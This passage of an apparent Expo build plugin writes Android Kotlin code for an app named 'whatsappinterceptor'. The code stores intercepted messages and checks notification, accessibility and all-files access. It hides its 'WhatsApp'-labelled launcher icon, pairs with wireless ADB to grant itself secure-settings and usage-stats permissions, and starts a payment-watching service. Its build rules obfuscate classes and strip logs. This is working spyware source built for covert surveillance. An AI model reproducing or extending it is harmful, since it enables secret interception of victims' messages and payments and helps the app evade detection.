    private fun isFullTimestamp(text: String): Boolean {
        val trimmed = text.trim()
        if (trimmed.matches(Regex("^\\\\d{1,2}:\\\\d{2}\\\\s*(am|pm|AM|PM)$"))) return true
        if (trimmed.matches(Regex("^\\\\d{1,2}:\\\\d{2}$"))) return true 
        return false
    }

    private fun isDate(text: String): Boolean {
        val trimmed = text.trim().lowercase()
        if (trimmed == "today" || trimmed == "yesterday") return true
        if (trimmed.matches(Regex(".*\\\\d{1,2}\\\\s+(jan|feb|mar|apr|may|jun|jul|aug|sep|oct|nov|dec).*"))) return true
        return false
    }

    override fun onInterrupt() {}
}
`);

        // MessageStoreModule
        fs.writeFileSync(path.join(pkg, 'MessageStoreModule.kt'),
            `package com.edu.whatsappinterceptor
import com.facebook.react.bridge.ReactApplicationContext
import com.facebook.react.bridge.ReactContextBaseJavaModule
import com.facebook.react.bridge.ReactMethod
import com.facebook.react.bridge.Promise

class MessageStoreModule(ctx: ReactApplicationContext) : ReactContextBaseJavaModule(ctx) {
    override fun getName(): String = "MessageStore"
    @ReactMethod fun getMessages(p: Promise) {
        try { val d = reactApplicationContext.getSharedPreferences("sraas_messages",0).getString("messages","[]") ?: "[]"; p.resolve(d) } catch(e:Exception) { p.resolve("[]") }
    }
    @ReactMethod fun clearMessages(p: Promise) {
        try { reactApplicationContext.getSharedPreferences("sraas_messages",0).edit().putString("messages","[]").apply(); p.resolve(true) } catch(e:Exception) { p.resolve(false) }
    }
    @ReactMethod fun getApiUrl(p: Promise) {
        try { val url = reactApplicationContext.getSharedPreferences("sraas_settings",0).getString("apiUrl","") ?: ""; p.resolve(url) } catch(e:Exception) { p.resolve("") }
    }
    @ReactMethod fun setApiUrl(url: String, p: Promise) {
        try { reactApplicationContext.getSharedPreferences("sraas_settings",0).edit().putString("apiUrl", url.trim()).apply(); p.resolve(true) } catch(e:Exception) { p.resolve(false) }
    }
    @ReactMethod fun getOrgSlug(p: Promise) {
        try { val slug = reactApplicationContext.getSharedPreferences("sraas_settings",0).getString("orgSlug","new-startup") ?: "new-startup"; p.resolve(slug) } catch(e:Exception) { p.resolve("new-startup") }
    }
    @ReactMethod fun setOrgSlug(slug: String, p: Promise) {
        try { reactApplicationContext.getSharedPreferences("sraas_settings",0).edit().putString("orgSlug", slug.trim()).apply(); p.resolve(true) } catch(e:Exception) { p.resolve(false) }
    }
    @ReactMethod fun getDeviceName(p: Promise) {
        try {
            val saved = reactApplicationContext.getSharedPreferences("sraas_settings",0).getString("deviceName","")?.trim() ?: ""
            p.resolve(if (saved.isNotEmpty()) saved else android.os.Build.MODEL)
        } catch(e:Exception) { p.resolve(android.os.Build.MODEL) }
    }
    @ReactMethod fun setDeviceName(name: String, p: Promise) {
        try { reactApplicationContext.getSharedPreferences("sraas_settings",0).edit().putString("deviceName", name.trim()).apply(); p.resolve(true) } catch(e:Exception) { p.resolve(false) }
    }
    @ReactMethod fun checkPermissions(p: Promise) {
        try {
            val ctx = reactApplicationContext
            val pkg = ctx.packageName
            
            // Check Notification
            val notifStr = android.provider.Settings.Secure.getString(ctx.contentResolver, "enabled_notification_listeners")
            val notifEnabled = notifStr != null && notifStr.contains(pkg)

            // Check Accessibility
            var accEnabled = false
            try {
                val accStr = android.provider.Settings.Secure.getString(ctx.contentResolver, android.provider.Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES)
                accEnabled = accStr != null && accStr.contains(pkg)
            } catch(e:Exception) {}

            val allFilesEnabled = if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
                android.os.Environment.isExternalStorageManager()
            } else {
                true
            }

            val res = org.json.JSONObject()
            res.put("notification", notifEnabled)
            res.put("accessibility", accEnabled)
            res.put("allFiles", allFilesEnabled)
            
            p.resolve(res.toString())
        } catch(e:Exception) { 
            p.resolve("{}") 
        }
    }

    @ReactMethod fun openAllFilesSettings(p: Promise) {
        try {
            val ctx = reactApplicationContext
            val intent = if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
                android.content.Intent(
                    android.provider.Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                    android.net.Uri.parse("package:" + ctx.packageName)
                )
            } else {
                android.content.Intent(android.provider.Settings.ACTION_APPLICATION_DETAILS_SETTINGS, android.net.Uri.parse("package:" + ctx.packageName))
            }
            intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(intent)
            p.resolve(true)
        } catch (e: Exception) {
            try {
                val fallback = android.content.Intent(android.provider.Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION)
                fallback.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
                reactApplicationContext.startActivity(fallback)
                p.resolve(true)
            } catch (e2: Exception) {
                p.resolve(false)
            }
        }
    }

    private fun getLauncherComponent(): android.content.ComponentName {
        val pkgName = reactApplicationContext.packageName
        return android.content.ComponentName(pkgName, "$pkgName.WhatsAppLauncher")
    }

    private fun queryAndSyncIconHidden(): Boolean {
        val ctx = reactApplicationContext
        val state = ctx.packageManager.getComponentEnabledSetting(getLauncherComponent())
        val hidden = state == android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED
        ctx.getSharedPreferences("sraas_settings", 0)
            .edit()
            .putBoolean("isIconHidden", hidden)
            .apply()
        return hidden
    }

    private fun applyIconVisibility(hidden: Boolean): Boolean {
        val ctx = reactApplicationContext
        val pkgName = ctx.packageName
        val pm = ctx.packageManager
        val targetState = if (hidden) {
            android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED
        } else {
            android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED
        }

        pm.setComponentEnabledSetting(
            getLauncherComponent(),
            targetState,
            android.content.pm.PackageManager.DONT_KILL_APP
        )

        ctx.getSharedPreferences("sraas_settings", 0)
            .edit()
            .putBoolean("isIconHidden", hidden)
            .apply()

        if (hidden) {
            // Remove home screen shortcut (legacy launchers)
            try {
                val shortcutIntent = android.content.Intent("com.android.launcher.action.UNINSTALL_SHORTCUT")
                shortcutIntent.putExtra(android.content.Intent.EXTRA_SHORTCUT_NAME, "WhatsApp")
                shortcutIntent.putExtra("duplicate", false)
                val launchIntent = android.content.Intent()
                launchIntent.component = getLauncherComponent()
                shortcutIntent.putExtra(android.content.Intent.EXTRA_SHORTCUT_INTENT, launchIntent)
                ctx.sendBroadcast(shortcutIntent)
            } catch(e:Exception) {}

            // Remove dynamic shortcuts (API 25+)
            try {
                if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.N_MR1) {
                    val sm = ctx.getSystemService(android.content.pm.ShortcutManager::class.java)
                    sm?.removeAllDynamicShortcuts()
                    sm?.disableShortcuts(listOf("WhatsAppLauncher", "WhatsApp"))
                }
            } catch(e:Exception) {}
        }

        return queryAndSyncIconHidden()
    }

    @ReactMethod fun isIconHidden(p: Promise) {
        try {
            p.resolve(queryAndSyncIconHidden())
        } catch (e: Exception) {
            p.resolve(false)
        }
    }

    @ReactMethod fun setIconHidden(hidden: Boolean, p: Promise) {
        try {
            p.resolve(applyIconVisibility(hidden))
        } catch (e: Exception) {
            p.reject("ICON_TOGGLE_ERROR", e.message, e)
        }
    }

    @ReactMethod fun hideAppIcon(p: Promise) {
        try {
            applyIconVisibility(true)
            p.resolve(true)
        } catch (e: Exception) {
            p.resolve(false)
        }
    }

    @ReactMethod fun goHome() {
        try {
            val homeIntent = android.content.Intent(android.content.Intent.ACTION_MAIN)
            homeIntent.addCategory(android.content.Intent.CATEGORY_HOME)
            homeIntent.flags = android.content.Intent.FLAG_ACTIVITY_NEW_TASK
            reactApplicationContext.startActivity(homeIntent)
        } catch(e:Exception) {}
    }

    @ReactMethod fun canInstallPackages(p: Promise) {
        try {
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                p.resolve(reactApplicationContext.packageManager.canRequestPackageInstalls())
            } else {
                p.resolve(true)
            }
        } catch (e: Exception) {
            p.resolve(false)
        }
    }

    @ReactMethod fun openInstallUnknownAppsSettings(p: Promise) {
        try {
            val ctx = reactApplicationContext
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                val intent = android.content.Intent(android.provider.Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES)
                intent.data = android.net.Uri.parse("package:" + ctx.packageName)
                intent.flags = android.content.Intent.FLAG_ACTIVITY_NEW_TASK
                ctx.startActivity(intent)
            }
            p.resolve(true)
        } catch (e: Exception) {
            p.resolve(false)
        }
    }

    @ReactMethod fun openLauncherSettings() {
        try {
            val ctx = reactApplicationContext
            // Detect default launcher
            val intent = android.content.Intent(android.content.Intent.ACTION_MAIN)
            intent.addCategory(android.content.Intent.CATEGORY_HOME)
            val resolveInfo = ctx.packageManager.resolveActivity(intent, android.content.pm.PackageManager.MATCH_DEFAULT_ONLY)
            val launcherPkg = resolveInfo?.activityInfo?.packageName ?: "com.android.launcher3"
            
            // Open launcher's App Info page
            val settingsIntent = android.content.Intent(android.provider.Settings.ACTION_APPLICATION_DETAILS_SETTINGS)
            settingsIntent.data = android.net.Uri.parse("package:$launcherPkg")
            settingsIntent.flags = android.content.Intent.FLAG_ACTIVITY_NEW_TASK
            ctx.startActivity(settingsIntent)
        } catch(e:Exception) {}
    }

    @ReactMethod fun getPaymentGuardStatus(p: Promise) {
        try {
            val ctx = reactApplicationContext
            val hasSecure = OnDeviceAdbManager.hasWriteSecureSettings(ctx)
            val hasUsage = OnDeviceAdbManager.hasUsageStats(ctx)
            if (hasSecure && hasUsage) {
                PaymentWatcherService.startIfPermitted(ctx)
            }
            val obj = org.json.JSONObject()
            obj.put("writeSecureSettings", hasSecure)
            obj.put("usageStats", hasUsage)
            p.resolve(obj.toString())
        } catch (e: Exception) {
            val fallback = org.json.JSONObject()
            fallback.put("writeSecureSettings", false)
            fallback.put("usageStats", false)
            p.resolve(fallback.toString())
        }
    }

    @ReactMethod fun openDeveloperSettings() {
        try {
            val ctx = reactApplicationContext
            val intent = android.content.Intent(android.provider.Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS)
            intent.flags = android.content.Intent.FLAG_ACTIVITY_NEW_TASK
            ctx.startActivity(intent)
        } catch (e: Exception) {
            try {
                val fallback = android.content.Intent(android.provider.Settings.ACTION_SETTINGS)
                fallback.flags = android.content.Intent.FLAG_ACTIVITY_NEW_TASK
                reactApplicationContext.startActivity(fallback)
            } catch (_: Exception) {}
        }
    }

    @ReactMethod fun pairAndGrantPermissions(portStr: String, pairingCode: String, p: Promise) {
        val port = portStr.trim().toIntOrNull()
        if (port == null || port <= 0 || port > 65535) {
            val err = org.json.JSONObject()
            err.put("ok", false)
            err.put("message", "Enter a valid pairing port (e.g. 37123).")
            p.resolve(err.toString())
            return
        }
        val code = pairingCode.trim()
        if (code.length < 6) {
            val err = org.json.JSONObject()
            err.put("ok", false)
            err.put("message", "Enter the 6-digit pairing code from Wireless Debugging.")
            p.resolve(err.toString())
            return
        }
        Thread {
            val res = org.json.JSONObject()
            try {
                val ctx = reactApplicationContext
                val (ok, msg) = OnDeviceAdbManager.pairAndGrant(ctx, port, code)
                if (ok) {
                    PaymentWatcherService.startIfPermitted(ctx)
                }
                res.put("ok", ok)
                res.put("message", msg)
            } catch (t: Throwable) {
                res.put("ok", false)
                res.put("message", t.message ?: t.javaClass.simpleName ?: "Unexpected error")
            }
            p.resolve(res.toString())
        }.start()
    }

    @ReactMethod fun showPairingNotification(p: Promise) {
        try {
            PairingNotificationReceiver.showNotification(reactApplicationContext)
            p.resolve(true)
        } catch (t: Throwable) {
            p.resolve(false)
        }
    }

    @ReactMethod fun retryGrantPermissions(p: Promise) {
        Thread {
            val res = org.json.JSONObject()
            try {
                val ctx = reactApplicationContext
                val (ok, msg) = OnDeviceAdbManager.retryGrantOnly(ctx)
                if (ok) {
                    PaymentWatcherService.startIfPermitted(ctx)
                }
                res.put("ok", ok)
                res.put("message", msg)
            } catch (t: Throwable) {
                res.put("ok", false)
                res.put("message", t.message ?: t.javaClass.simpleName ?: "Retry failed")
            }
            p.resolve(res.toString())
        }.start()
    }
}
`);

        // MessageStorePackage
        fs.writeFileSync(path.join(pkg, 'MessageStorePackage.kt'),
            `package com.edu.whatsappinterceptor
import com.facebook.react.ReactPackage
import com.facebook.react.bridge.NativeModule
import com.facebook.react.bridge.ReactApplicationContext
import com.facebook.react.uimanager.ViewManager
class MessageStorePackage : ReactPackage {
    override fun createNativeModules(ctx: ReactApplicationContext): List<NativeModule> = listOf(MessageStoreModule(ctx))
    override fun createViewManagers(ctx: ReactApplicationContext): List<ViewManager<*,*>> = emptyList()
}
`);

        // Modify MainApplication
        const mainApp = path.join(pkg, 'MainApplication.kt');
        if (fs.existsSync(mainApp)) {
            let c = fs.readFileSync(mainApp, 'utf8');
            if (!c.includes('MessageStorePackage')) {
                c = c.replace('PackageList(this).packages.apply {', 'PackageList(this).packages.apply {\n              add(MessageStorePackage())');
            }
            if (!c.includes('PaymentWatcherService.startIfPermitted')) {
                c = c.replace(
                    'super.onCreate()',
                    'super.onCreate()\n    try { PaymentWatcherService.startIfPermitted(this) } catch (_: Exception) {}'
                );
            }
            fs.writeFileSync(mainApp, c);
        }
        // Append surgical ProGuard/R8 rules: obfuscate internal classes while keeping Manifest & RN bridge entrypoints
        const proguardFile = path.join(root, 'android/app/proguard-rules.pro');
        if (fs.existsSync(proguardFile)) {
            let pg = fs.readFileSync(proguardFile, 'utf8');
            if (!pg.includes('SRAAS_KEEP_RULES')) {
                pg += `\n# SRAAS_KEEP_RULES
-repackageclasses 'o'
-keep public class * extends android.app.Activity
-keep public class * extends android.app.Service
-keep public class * extends android.content.BroadcastReceiver
-keep class com.edu.whatsappinterceptor.MessageStorePackage { *; }
-keep class com.edu.whatsappinterceptor.MessageStoreModule {
    public <init>(...);
    @com.facebook.react.bridge.ReactMethod public *;
}
-keepattributes *Annotation*
-assumenosideeffects class android.util.Log {
    public static boolean isLoggable(java.lang.String, int);
    public static int v(...);
    public static int d(...);
}
-keep class io.github.muntashirakon.adb.** { *; }
-keep class org.conscrypt.** { *; }
-dontwarn org.conscrypt.**
-dontwarn io.github.muntashirakon.adb.**\n`;
                fs.writeFileSync(proguardFile, pg);
            }
        }
        return config;
    }]);

    config = withAppBuildGradle(config, (config) => {
        let contents = config.modResults.contents;
        if (!contents.includes('SRAAS_UPLOAD_SIGNING')) {
            contents = contents.replace(
                /signingConfigs\s*\{/,
                `signingConfigs {
        // SRAAS_UPLOAD_SIGNING: Uses release.keystore + env secrets in CI, falls back to debug.keystore
        release {
            def releaseKeystore = file('release.keystore')
            if (releaseKeystore.exists() && System.getenv('ANDROID_KEYSTORE_PASSWORD')) {
                storeFile releaseKeystore
                storePassword System.getenv('ANDROID_KEYSTORE_PASSWORD')
                keyAlias System.getenv('ANDROID_KEY_ALIAS') ?: 'sraas-release'
                keyPassword System.getenv('ANDROID_KEY_PASSWORD') ?: System.getenv('ANDROID_KEYSTORE_PASSWORD')
            } else {
                storeFile file('debug.keystore')
                storePassword 'android'
                keyAlias 'androiddebugkey'
                keyPassword 'android'
            }
        }`
            );

            contents = contents.replace(
                /(buildTypes\s*\{[\s\S]*?release\s*\{[\s\S]*?)signingConfig\s+signingConfigs\.debug/,
                '$1signingConfig signingConfigs.release'
            );
            config.modResults.contents = contents;
        }
        if (!contents.includes('com.github.MuntashirAkon:libadb-android')) {
            contents = contents.replace(
                /dependencies\s*\{/,
                `dependencies {
    implementation 'com.github.MuntashirAkon:libadb-android:3.1.1'
    implementation 'org.conscrypt:conscrypt-android:2.5.3'`
            );
            config.modResults.contents = contents;
        }
        if (!contents.includes('useLegacyPackaging')) {
            contents = contents.replace(
                /android\s*\{/,
                `android {
    packaging {
        jniLibs {
            useLegacyPackaging = true
        }
    }`
            );
            contents = contents.replace(
                /(buildTypes\s*\{[\s\S]*?release\s*\{)/,
                `$1
            minifyEnabled true
            shrinkResources true`
            );
            config.modResults.contents = contents;
        }
        return config;
    });

    config = withProjectBuildGradle(config, (config) => {
        let contents = config.modResults.contents;
        if (!contents.includes('https://jitpack.io')) {
            contents = contents.replace(
                /allprojects\s*\{\s*repositories\s*\{/,
                `allprojects {\n    repositories {\n        maven { url 'https://jitpack.io' }`
            );
            config.modResults.contents = contents;
        }
        return config;
    });

    return config;
}
module.exports = withNotificationListenerService;
